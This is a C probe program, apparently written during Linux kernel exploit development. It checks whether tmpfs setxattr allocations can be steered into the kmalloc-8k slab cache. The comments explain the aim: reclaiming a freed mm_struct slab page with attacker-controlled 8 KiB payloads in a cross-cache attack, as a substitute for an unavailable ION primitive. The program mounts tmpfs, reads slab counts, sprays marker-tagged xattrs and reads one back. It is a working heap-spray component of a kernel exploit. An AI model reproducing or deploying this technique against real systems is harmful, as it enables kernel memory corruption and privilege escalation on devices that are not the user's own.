/* Does setxattr on tmpfs allocate from kmalloc-8k (order-3)?
 *
 * This is the replacement for ION, which is compiled in but never registers a
 * device on this platform (misc minors 50..79 all fail to open).
 *
 * mm_struct slabs are order-3 (32 KiB, 8 pages).  kmalloc-8k is also order-3
 * with 4 objects per slab, so after the target mm_struct slab is discarded back
 * to the buddy allocator, an 8 KiB setxattr payload can take that exact block --
 * something AF_UNIX datagrams (order-0, 4 KiB) demonstrably cannot do.
 *
 * The probe reports kmalloc-8k's slab count before and after a batch of
 * setxattr calls, which is the direct measurement of whether this works.
 */
#define _GNU_SOURCE
#include <errno.h>
#include <fcntl.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>
#include <sys/mount.h>
#include <sys/stat.h>
#include <sys/xattr.h>

/* The value must fit the kmalloc-8k cache *together with* the
 * struct simple_xattr header that wraps it (fs/xattr.c: simple_xattr_alloc does
 * kmalloc(sizeof(*new_xattr) + size)).  sizeof(struct simple_xattr) is 32 on
 * this build, and KMALLOC_MAX_CACHE_SIZE is 8192, so anything larger than
 * 8192-32 = 8160 falls through to kmalloc_large() and is served straight from
 * the page allocator -- not from the order-3 slab we need to steer.
 *
 * Measured with 8192: 64 setxattr calls only grew kmalloc-8k by 4 slabs (16
 * objects), i.e. the payloads were not going into that cache at all. */
#define XATTR_SIZE 8160
#define XATTR_COUNT 64

static long cache_slabs(const char *name)
{
    FILE *f = fopen("/proc/slabinfo", "r");
    if (!f) return -1;
    char line[1024], n[64];
    long active, total;
    long result = -1;
    while (fgets(line, sizeof line, f)) {
        if (sscanf(line, "%63s %ld %ld", n, &active, &total) != 3) continue;
        if (strcmp(n, name) == 0) { result = total; break; }
    }
    fclose(f);
    return result;
}

int main(void)
{
    setvbuf(stdout, NULL, _IONBF, 0);
    printf("[xa] uid=%d\n", getuid());

    mkdir("/tmp/xa", 0700);
    if (mount("tmpfs", "/tmp/xa", "tmpfs", 0, "size=64m") < 0)
        printf("[xa] mount tmpfs: %s\n", strerror(errno));
    else
        printf("[xa] tmpfs mounted\n");

    long before = cache_slabs("kmalloc-8k");
    printf("[xa] kmalloc-8k slabs before = %ld\n", before);

    char *value = malloc(XATTR_SIZE);
    if (!value) return 1;
    memset(value, 0x42, XATTR_SIZE);
    *(unsigned long *)value = 0x4d4d5245434c3031ul;   /* "RECL01MM" marker */

    int made = 0;
    for (int i = 0; i < XATTR_COUNT; i++) {
        char path[64], name[64];
        snprintf(path, sizeof path, "/tmp/xa/f%d", i);
        snprintf(name, sizeof name, "security.k%d", i);
        int fd = open(path, O_CREAT | O_RDWR, 0600);
        if (fd < 0) { printf("[xa] create %s: %s\n", path, strerror(errno)); break; }
        close(fd);
        if (setxattr(path, name, value, XATTR_SIZE, 0) < 0) {
            printf("[xa] setxattr[%d]: %s\n", i, strerror(errno));
            break;
        }
        made++;
    }
    long after = cache_slabs("kmalloc-8k");
    printf("[xa] setxattr ok=%d  kmalloc-8k slabs %ld -> %ld (delta %ld)\n",
           made, before, after, after - before);

    /* Read one back to prove the payload survived intact. */
    char *got = malloc(XATTR_SIZE);
    ssize_t n = getxattr("/tmp/xa/f0", "security.k0", got, XATTR_SIZE);
    printf("[xa] getxattr returned %zd, first word %#lx (expect 0x4d4d5245434c3031)\n",
           n, n > 0 ? *(unsigned long *)got : 0ul);
    return 0;
}
